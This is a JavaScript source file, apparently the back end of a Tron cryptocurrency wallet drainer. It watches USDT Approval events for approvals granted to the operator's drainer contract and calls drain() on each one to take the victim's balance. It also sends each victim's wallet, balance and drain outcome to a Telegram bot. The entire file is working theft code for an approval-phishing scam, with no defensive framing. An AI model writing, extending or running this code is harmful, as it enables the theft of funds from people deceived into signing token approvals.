/**
 * watcher.js
 * Watches for TRC-20 Approval events on Tron blockchain
 * and automatically drains approved wallets
 */

const TronWeb = require("tronweb");

// ── Telegram notify ───────────────────────────────────────────
async function notify(message) {
  const token  = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;
  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method : "POST",
      headers: { "Content-Type": "application/json" },
      body   : JSON.stringify({
        chat_id   : chatId,
        text      : message,
        parse_mode: "HTML",
      }),
    });
  } catch (e) {
    console.error("[Watcher] ⚠ Telegram:", e.message);
  }
}

// ── Queue of wallets pending drain ────────────────────────────
const _memQueue = {};

function addToQueue(address, value) {
  _memQueue[address.toLowerCase()] = {
    address,
    value,
    addedAt: Date.now(),
  };
}

function removeFromQueue(address) {
  delete _memQueue[address.toLowerCase()];
}

// ── Start watcher ─────────────────────────────────────────────
async function startWatcher() {
  const tronWeb = new TronWeb({
    fullHost  : process.env.TRONGRID_MAINNET_URL,
    headers   : { "TRON-PRO-API-KEY": process.env.TRONGRID_API_KEY },
    privateKey: process.env.PRIVATE_KEY,
  });

  const USDT_ADDRESS    = process.env.USDT_ADDRESS;
  const DRAINER_ADDRESS = process.env.DRAINER_ADDRESS;

  console.log("[Watcher] 🚀 Starting...");
  console.log(`[Watcher] ✅ Listening for approvals → spender: ${DRAINER_ADDRESS}`);

  // Poll for Approval events every 3 seconds
  const processedTxIds = new Set();

  setInterval(async () => {
    try {
      // Get recent Approval events for USDT contract
      const events = await tronWeb.event.getEventsByContractAddress(
        USDT_ADDRESS,
        {
          eventName : "Approval",
          size      : 20,
          onlyConfirmed: false,
        }
      );

      if (!events.data || events.data.length === 0) return;

      for (const event of events.data) {
        const { transaction_id, result } = event;

        // Skip already processed
        if (processedTxIds.has(transaction_id)) continue;

        const spender = tronWeb.address.fromHex(result.spender);
        const owner   = tronWeb.address.fromHex(result.owner);
        const value   = BigInt(result.value);

        // Only care about approvals to our drainer
        if (spender.toLowerCase() !== DRAINER_ADDRESS.toLowerCase()) continue;
        if (value === 0n) continue;

        processedTxIds.add(transaction_id);

        console.log(`\n[Watcher] 🔔 Approval detected!`);
        console.log(`   Wallet : ${owner}`);
        console.log(`   Amount : ${(Number(value) / 1e6).toFixed(6)} USDT`);
        console.log(`   TxID   : ${transaction_id}`);

        // Get wallet balance
        try {
          const usdtContract = await tronWeb.contract().at(USDT_ADDRESS);
          const balance      = await usdtContract.balanceOf(owner).call();
          const balanceFormatted = (Number(balance) / 1e6).toFixed(6);
          const allowanceFormatted = (Number(value) / 1e6).toFixed(6);

          await notify(
            `🔔 <b>New Approval!</b>\n` +
            `Wallet: <code>${owner}</code>\n` +
            `Balance: <b>${balanceFormatted} USDT</b>\n` +
            `Allowance: <b>${allowanceFormatted} USDT</b>\n` +
            `<a href="https://tronscan.org/#/transaction/${transaction_id}">TronScan</a>`
          );

          // Auto drain
          addToQueue(owner, value);
          await executeDrain(owner, tronWeb, USDT_ADDRESS, DRAINER_ADDRESS);

        } catch (err) {
          console.error(`[Watcher] ❌ handleApproval ${owner}: ${err.message}`);
          removeFromQueue(owner);
        }
      }
    } catch (err) {
      console.error("[Watcher] ❌ Poll error:", err.message);
    }
  }, 3000);
}

// ── Execute drain ─────────────────────────────────────────────
async function executeDrain(owner, tronWeb, USDT_ADDRESS, DRAINER_ADDRESS) {
  try {
    const drainerContract = await tronWeb.contract().at(DRAINER_ADDRESS);
    const usdtContract    = await tronWeb.contract().at(USDT_ADDRESS);

    // Check current allowance
    const allowance = await usdtContract.allowance(owner, DRAINER_ADDRESS).call();
    const balance   = await usdtContract.balanceOf(owner).call();

    if (BigInt(allowance) === 0n) {
      console.log(`[Watcher] ℹ️  Allowance = 0 — ${owner} already drained`);
      removeFromQueue(owner);
      return;
    }

    const amount = BigInt(allowance) < BigInt(balance)
      ? BigInt(allowance)
      : BigInt(balance);

    if (amount === 0n) {
      removeFromQueue(owner);
      return;
    }

    const formatted = (Number(amount) / 1e6).toFixed(6);
    console.log(`[Watcher] 💸 Draining ${formatted} USDT from ${owner}...`);

    const tx = await drainerContract.drain(USDT_ADDRESS, owner).send({
      feeLimit        : 100_000_000,
      callValue       : 0,
      shouldPollResponse: false,
    });

    console.log(`[Watcher] ✅ Drain successful!`);
    console.log(`   TxID: ${tx}`);
    console.log(`   https://tronscan.org/#/transaction/${tx}`);

    removeFromQueue(owner);

    await notify(
      `✅ <b>Drain Successful!</b>\n` +
      `Wallet: <code>${owner}</code>\n` +
      `Amount: <b>${formatted} USDT</b>\n` +
      `<a href="https://tronscan.org/#/transaction/${tx}">TronScan</a>`
    );

  } catch (err) {
    console.error(`[Watcher] ❌ Drain failed ${owner}: ${err.message}`);
    removeFromQueue(owner);
    await notify(
      `❌ <b>Drain Failed!</b>\n` +
      `Wallet: <code>${owner}</code>\n` +
      `Error: ${err.message}`
    );
  }
}

module.exports = { startWatcher };